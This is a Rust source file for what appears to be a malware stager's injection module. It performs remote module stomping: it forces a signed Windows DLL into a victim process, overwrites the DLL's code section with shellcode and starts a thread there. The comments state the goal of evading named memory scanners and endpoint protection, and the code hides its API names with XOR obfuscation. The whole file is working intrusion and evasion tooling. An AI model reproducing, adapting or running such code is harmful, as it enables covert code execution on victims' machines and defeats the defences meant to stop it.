// inject.rs — Remote module stomping for thornldr_stager.
//
// Replaces section-map injection with classical remote module stomping
// against xpsservices.dll:
//
//   1. NtAllocateVirtualMemory in the target for a small RW page, then
//      NtWriteVirtualMemory the ASCII path "C:\Windows\System32\xpsservices.dll".
//   2. NtCreateThreadEx(target, LoadLibraryA, remote_path) to force-load the
//      DLL into the target. Wait for the thread with NtWaitForSingleObject.
//   3. CreateToolhelp32Snapshot(TH32CS_SNAPMODULE|TH32CS_SNAPMODULE32, pid) +
//      Module32FirstW/NextW to locate xpsservices' base address and image size
//      inside the target.
//   4. NtReadVirtualMemory the first page of PE headers out of the target,
//      parse the section table, and find the first executable section's RVA
//      and VirtualSize.
//   5. NtProtectVirtualMemory(.text, RW) → NtWriteVirtualMemory(shellcode) →
//      NtProtectVirtualMemory(.text, RX).
//   6. NtCreateThreadEx(target, .text_start). The thread runs inside a
//      MEM_IMAGE region backed by a signed Microsoft DLL on disk, so no
//      unbacked RX ever appears in the victim — memory scanners that key on
//      freshly-mapped executable sections (Elastic Memory Threat Prevention,
//      PE-sieve) have nothing to flag.
//
// Pool contract: `pub unsafe fn run(pid, target, shellcode) -> bool`.

use core::ffi::c_void;
use core::sync::atomic::AtomicPtr;

use crate::resolver::{resolve_cached, xor_const, ENC_KERNEL32, ENC_NTDLL};

// ── Win32 constants ─────────────────────────────────────────────────────────
const PAGE_READWRITE:      u32 = 0x04;
const PAGE_EXECUTE_READ:   u32 = 0x20;
const MEM_COMMIT:          u32 = 0x0000_1000;
const MEM_RESERVE:         u32 = 0x0000_2000;
const TH32CS_SNAPMODULE:   u32 = 0x0000_0008;
const TH32CS_SNAPMODULE32: u32 = 0x0000_0010;
const THREAD_ALL_ACCESS:   u32 = 0x001F_FFFF;
const SCN_MEM_EXECUTE:     u32 = 0x2000_0000;
const INVALID_HANDLE:      *mut c_void = -1isize as *mut c_void;

// xpsservices.dll — same sacrificial DLL the loader uses. Large .text, never
// loaded by RuntimeBroker/sihost/ctfmon under normal conditions. See
// tools/thornldr/src/loader.rs for the rationale.
const STOMP_PATH:  &[u8] = b"C:\\Windows\\System32\\xpsservices.dll\0";
const STOMP_NAME:  &[u8] = b"xpsservices.dll";

// ── Types ───────────────────────────────────────────────────────────────────
#[repr(C)]
struct ModuleEntry32W {
    dw_size:         u32,
    th32_module_id:  u32,
    th32_process_id: u32,
    glbl_cnt_usage:  u32,
    proc_cnt_usage:  u32,
    mod_base_addr:   *mut u8,
    mod_base_size:   u32,
    h_module:        *mut c_void,
    sz_module:       [u16; 256],
    sz_exe_path:     [u16; 260],
}
impl ModuleEntry32W {
    fn zero() -> Self { unsafe { core::mem::zeroed() } }
}

// ── Function pointer types ──────────────────────────────────────────────────
// kernel32
type FnSnapshot       = unsafe extern "system" fn(u32, u32) -> *mut c_void;
type FnModule32FirstW = unsafe extern "system" fn(*mut c_void, *mut ModuleEntry32W) -> i32;
type FnModule32NextW  = unsafe extern "system" fn(*mut c_void, *mut ModuleEntry32W) -> i32;
type FnCloseHandle    = unsafe extern "system" fn(*mut c_void) -> i32;

// ntdll
type FnNtAllocateVirtualMemory = unsafe extern "system" fn(
    *mut c_void, *mut *mut c_void, usize, *mut usize, u32, u32,
) -> i32;
type FnNtWriteVirtualMemory = unsafe extern "system" fn(
    *mut c_void, *mut c_void, *const c_void, usize, *mut usize,
) -> i32;
type FnNtReadVirtualMemory = unsafe extern "system" fn(
    *mut c_void, *const c_void, *mut c_void, usize, *mut usize,
) -> i32;
type FnNtProtectVirtualMemory = unsafe extern "system" fn(
    *mut c_void, *mut *mut c_void, *mut usize, u32, *mut u32,
) -> i32;
type FnNtCreateThreadEx = unsafe extern "system" fn(
    *mut *mut c_void, u32, *mut c_void, *mut c_void, *const c_void,
    *mut c_void, u32, usize, usize, usize, *mut c_void,
) -> i32;
type FnNtWaitForSingleObject = unsafe extern "system" fn(
    *mut c_void, i32, *mut i64,
) -> i32;
type FnNtClose = unsafe extern "system" fn(*mut c_void) -> i32;

// ── Resolver slots ──────────────────────────────────────────────────────────
// kernel32
static SLOT_SNAP:    AtomicPtr<c_void> = AtomicPtr::new(core::ptr::null_mut());
static SLOT_M32F:    AtomicPtr<c_void> = AtomicPtr::new(core::ptr::null_mut());
static SLOT_M32N:    AtomicPtr<c_void> = AtomicPtr::new(core::ptr::null_mut());
static SLOT_HCLOSE:  AtomicPtr<c_void> = AtomicPtr::new(core::ptr::null_mut());
static SLOT_LOADLIB: AtomicPtr<c_void> = AtomicPtr::new(core::ptr::null_mut());
// ntdll
static SLOT_ALLOC:   AtomicPtr<c_void> = AtomicPtr::new(core::ptr::null_mut());
static SLOT_WRITE:   AtomicPtr<c_void> = AtomicPtr::new(core::ptr::null_mut());
static SLOT_READ:    AtomicPtr<c_void> = AtomicPtr::new(core::ptr::null_mut());
static SLOT_PROTECT: AtomicPtr<c_void> = AtomicPtr::new(core::ptr::null_mut());
static SLOT_THREAD:  AtomicPtr<c_void> = AtomicPtr::new(core::ptr::null_mut());
static SLOT_WAIT:    AtomicPtr<c_void> = AtomicPtr::new(core::ptr::null_mut());
static SLOT_NTCLOSE: AtomicPtr<c_void> = AtomicPtr::new(core::ptr::null_mut());

const ENC_SNAP:    [u8; 25] = xor_const(*b"CreateToolhelp32Snapshot\0");
const ENC_M32F:    [u8; 15] = xor_const(*b"Module32FirstW\0");
const ENC_M32N:    [u8; 14] = xor_const(*b"Module32NextW\0");
const ENC_HCLOSE:  [u8; 12] = xor_const(*b"CloseHandle\0");
const ENC_LOADLIB: [u8; 13] = xor_const(*b"LoadLibraryA\0");

const ENC_ALLOC:   [u8; 24] = xor_const(*b"NtAllocateVirtualMemory\0");
const ENC_WRITE:   [u8; 21] = xor_const(*b"NtWriteVirtualMemory\0");
const ENC_READ:    [u8; 20] = xor_const(*b"NtReadVirtualMemory\0");
const ENC_PROTECT: [u8; 23] = xor_const(*b"NtProtectVirtualMemory\0");
const ENC_THREAD:  [u8; 16] = xor_const(*b"NtCreateThreadEx");
const ENC_WAIT:    [u8; 22] = xor_const(*b"NtWaitForSingleObject\0");
const ENC_NTCLOSE: [u8;  9] = xor_const(*b"NtClose\0\0");

#[inline] unsafe fn p_snap() -> Option<FnSnapshot> {
    let p = resolve_cached(&SLOT_SNAP, &ENC_KERNEL32, &ENC_SNAP);
    if p.is_null() { None } else { Some(core::mem::transmute(p)) }
}
#[inline] unsafe fn p_m32f() -> Option<FnModule32FirstW> {
    let p = resolve_cached(&SLOT_M32F, &ENC_KERNEL32, &ENC_M32F);
    if p.is_null() { None } else { Some(core::mem::transmute(p)) }
}
#[inline] unsafe fn p_m32n() -> Option<FnModule32NextW> {
    let p = resolve_cached(&SLOT_M32N, &ENC_KERNEL32, &ENC_M32N);
    if p.is_null() { None } else { Some(core::mem::transmute(p)) }
}
#[inline] unsafe fn p_hclose() -> Option<FnCloseHandle> {
    let p = resolve_cached(&SLOT_HCLOSE, &ENC_KERNEL32, &ENC_HCLOSE);
    if p.is_null() { None } else { Some(core::mem::transmute(p)) }
}
#[inline] unsafe fn p_loadlib() -> *mut u8 {
    resolve_cached(&SLOT_LOADLIB, &ENC_KERNEL32, &ENC_LOADLIB)
}
#[inline] unsafe fn p_alloc() -> Option<FnNtAllocateVirtualMemory> {
    let p = resolve_cached(&SLOT_ALLOC, &ENC_NTDLL, &ENC_ALLOC);
    if p.is_null() { None } else { Some(core::mem::transmute(p)) }
}
#[inline] unsafe fn p_write() -> Option<FnNtWriteVirtualMemory> {
    let p = resolve_cached(&SLOT_WRITE, &ENC_NTDLL, &ENC_WRITE);
    if p.is_null() { None } else { Some(core::mem::transmute(p)) }
}
#[inline] unsafe fn p_read() -> Option<FnNtReadVirtualMemory> {
    let p = resolve_cached(&SLOT_READ, &ENC_NTDLL, &ENC_READ);
    if p.is_null() { None } else { Some(core::mem::transmute(p)) }
}
#[inline] unsafe fn p_protect() -> Option<FnNtProtectVirtualMemory> {
    let p = resolve_cached(&SLOT_PROTECT, &ENC_NTDLL, &ENC_PROTECT);
    if p.is_null() { None } else { Some(core::mem::transmute(p)) }
}
#[inline] unsafe fn p_thread() -> Option<FnNtCreateThreadEx> {
    let p = resolve_cached(&SLOT_THREAD, &ENC_NTDLL, &ENC_THREAD);
    if p.is_null() { None } else { Some(core::mem::transmute(p)) }
}
#[inline] unsafe fn p_wait() -> Option<FnNtWaitForSingleObject> {
    let p = resolve_cached(&SLOT_WAIT, &ENC_NTDLL, &ENC_WAIT);
    if p.is_null() { None } else { Some(core::mem::transmute(p)) }
}
#[inline] unsafe fn p_ntclose() -> Option<FnNtClose> {
    let p = resolve_cached(&SLOT_NTCLOSE, &ENC_NTDLL, &ENC_NTCLOSE);
    if p.is_null() { None } else { Some(core::mem::transmute(p)) }
}

// ── Helpers ─────────────────────────────────────────────────────────────────

/// Case-insensitive compare of a NUL-terminated wide name against an ASCII
/// byte slice. Same pattern as enum_procs::wide_eq_ascii_ci.
fn wide_eq_ascii_ci(w: &[u16], ascii: &[u8]) -> bool {
    let wlen = w.iter().position(|&c| c == 0).unwrap_or(w.len());
    if wlen != ascii.len() { return false; }
    for i in 0..wlen {
        let c = w[i];
        if c > 0x7F { return false; }
        let wl = if (b'A' as u16..=b'Z' as u16).contains(&c) { c + 0x20 } else { c };
        let a  = ascii[i];
        let al = if (b'A'..=b'Z').contains(&a) { a + 0x20 } else { a };
        if wl != al as u16 { return false; }
    }
    true
}

/// Parse the first 4 KB of a PE image in memory and return
/// (first executable section RVA, VirtualSize). Section names are ignored —
/// the first RX section is used (this is reliably .text for MS system DLLs).
fn parse_first_exec_section(hdr: &[u8]) -> Option<(u32, u32)> {
    if hdr.len() < 0x40 { return None; }
    let e_lfanew = u32::from_le_bytes([hdr[0x3C], hdr[0x3D], hdr[0x3E], hdr[0x3F]]) as usize;
    if e_lfanew + 24 >= hdr.len() { return None; }
    if &hdr[e_lfanew..e_lfanew + 4] != b"PE\0\0" { return None; }

    // FileHeader: NumberOfSections u16 @+6, SizeOfOptionalHeader u16 @+20
    let num_sec  = u16::from_le_bytes([hdr[e_lfanew + 6],  hdr[e_lfanew + 7]])  as usize;
    let size_opt = u16::from_le_bytes([hdr[e_lfanew + 20], hdr[e_lfanew + 21]]) as usize;
    let first    = e_lfanew + 24 + size_opt;

    let mut i = 0;
    while i < num_sec {
        let s = first + i * 40;
        if s + 40 > hdr.len() { return None; }
        let virt_size = u32::from_le_bytes([hdr[s + 8],  hdr[s + 9],  hdr[s + 10], hdr[s + 11]]);
        let virt_rva  = u32::from_le_bytes([hdr[s + 12], hdr[s + 13], hdr[s + 14], hdr[s + 15]]);
        let chars     = u32::from_le_bytes([hdr[s + 36], hdr[s + 37], hdr[s + 38], hdr[s + 39]]);
        if (chars & SCN_MEM_EXECUTE) != 0 {
            return Some((virt_rva, virt_size));
        }
        i += 1;
    }
    None
}

// ── Public API ──────────────────────────────────────────────────────────────

/// Caller must enumerate and open a target process before calling run().
pub const SPAWNS_OWN_TARGET: bool = false;

/// Stomp xpsservices.dll in `target` (identified by `pid` + open handle) and
/// start a thread at the stomped .text. Returns true on success.
pub unsafe fn run(pid: u32, target: *mut c_void, shellcode: &[u8]) -> bool {
    // Resolve kernel32
    let snap_f    = match p_snap()    { Some(f) => f, None => return false };
    let m32f_f    = match p_m32f()    { Some(f) => f, None => return false };
    let m32n_f    = match p_m32n()    { Some(f) => f, None => return false };
    let hclose_f  = match p_hclose()  { Some(f) => f, None => return false };
    let ll_addr   = p_loadlib();
    if ll_addr.is_null() { return false; }

    // Resolve ntdll
    let alloc_f   = match p_alloc()   { Some(f) => f, None => return false };
    let write_f   = match p_write()   { Some(f) => f, None => return false };
    let read_f    = match p_read()    { Some(f) => f, None => return false };
    let protect_f = match p_protect() { Some(f) => f, None => return false };
    let thread_f  = match p_thread()  { Some(f) => f, None => return false };
    let wait_f    = match p_wait()    { Some(f) => f, None => return false };
    let ntclose_f = match p_ntclose() { Some(f) => f, None => return false };

    // ── Step 1: allocate a remote RW page for the DLL path string ──────────
    let mut remote_path: *mut c_void = core::ptr::null_mut();
    let mut path_size: usize = STOMP_PATH.len();
    let st = alloc_f(
        target, &mut remote_path, 0, &mut path_size,
        MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE,
    );
    if st < 0 || remote_path.is_null() { return false; }

    // ── Step 2: write the DLL path into the target ─────────────────────────
    let mut written: usize = 0;
    let st = write_f(
        target, remote_path,
        STOMP_PATH.as_ptr() as *const c_void,
        STOMP_PATH.len(), &mut written,
    );
    if st < 0 || written != STOMP_PATH.len() { return false; }

    // ── Step 3: remote-create a thread at LoadLibraryA(remote_path) ────────
    let mut ll_thread: *mut c_void = core::ptr::null_mut();
    let st = thread_f(
        &mut ll_thread, THREAD_ALL_ACCESS, core::ptr::null_mut(),
        target, ll_addr as *const c_void, remote_path,
        0, 0, 0, 0, core::ptr::null_mut(),
    );
    if st < 0 || ll_thread.is_null() { return false; }

    // ── Step 4: wait for LoadLibrary to complete, then close its handle ────
    let _ = wait_f(ll_thread, 0, core::ptr::null_mut());
    let _ = ntclose_f(ll_thread);

    // ── Step 5: find xpsservices.dll's base in the target via toolhelp ─────
    let snap = snap_f(TH32CS_SNAPMODULE | TH32CS_SNAPMODULE32, pid);
    if snap.is_null() || snap == INVALID_HANDLE { return false; }

    let mut stomp_base: *mut u8 = core::ptr::null_mut();
    let mut stomp_size: u32     = 0;
    let mut me = ModuleEntry32W::zero();
    me.dw_size = core::mem::size_of::<ModuleEntry32W>() as u32;
    if m32f_f(snap, &mut me) != 0 {
        loop {
            if wide_eq_ascii_ci(&me.sz_module, STOMP_NAME) {
                stomp_base = me.mod_base_addr;
                stomp_size = me.mod_base_size;
                break;
            }
            let mut next = ModuleEntry32W::zero();
            next.dw_size = core::mem::size_of::<ModuleEntry32W>() as u32;
            if m32n_f(snap, &mut next) == 0 { break; }
            me = next;
        }
    }
    let _ = hclose_f(snap);
    if stomp_base.is_null() || (stomp_size as usize) < shellcode.len() {
        return false;
    }

    // ── Step 6: read the remote PE headers, parse the first RX section ─────
    let mut hdr_buf: [u8; 4096] = [0; 4096];
    let mut bytes_read: usize = 0;
    let st = read_f(
        target, stomp_base as *const c_void,
        hdr_buf.as_mut_ptr() as *mut c_void,
        hdr_buf.len(), &mut bytes_read,
    );
    if st < 0 || bytes_read < 0x400 { return false; }

    let (text_rva, text_size) = match parse_first_exec_section(&hdr_buf) {
        Some(p) => p,
        None => return false,
    };
    if (text_size as usize) < shellcode.len() { return false; }
    let text_remote = stomp_base.add(text_rva as usize);

    // ── Step 7: flip .text → RW in the target ──────────────────────────────
    let mut prot_base = text_remote as *mut c_void;
    let mut prot_size: usize = shellcode.len();
    let mut old_prot: u32 = 0;
    let st = protect_f(
        target, &mut prot_base, &mut prot_size,
        PAGE_READWRITE, &mut old_prot,
    );
    if st < 0 { return false; }

    // ── Step 8: write shellcode over .text ─────────────────────────────────
    let mut written: usize = 0;
    let st = write_f(
        target, text_remote as *mut c_void,
        shellcode.as_ptr() as *const c_void,
        shellcode.len(), &mut written,
    );
    if st < 0 || written != shellcode.len() { return false; }

    // ── Step 9: flip .text back to RX ──────────────────────────────────────
    let mut prot_base2 = text_remote as *mut c_void;
    let mut prot_size2: usize = shellcode.len();
    let mut old_prot2: u32 = 0;
    let st = protect_f(
        target, &mut prot_base2, &mut prot_size2,
        PAGE_EXECUTE_READ, &mut old_prot2,
    );
    if st < 0 { return false; }

    // ── Step 10: kick a thread at the stomped .text entry ──────────────────
    let mut h_thread: *mut c_void = core::ptr::null_mut();
    let st = thread_f(
        &mut h_thread, THREAD_ALL_ACCESS, core::ptr::null_mut(),
        target, text_remote as *const c_void, core::ptr::null_mut(),
        0, 0, 0, 0, core::ptr::null_mut(),
    );
    if st >= 0 && !h_thread.is_null() {
        let _ = ntclose_f(h_thread);
    }
    st >= 0
}
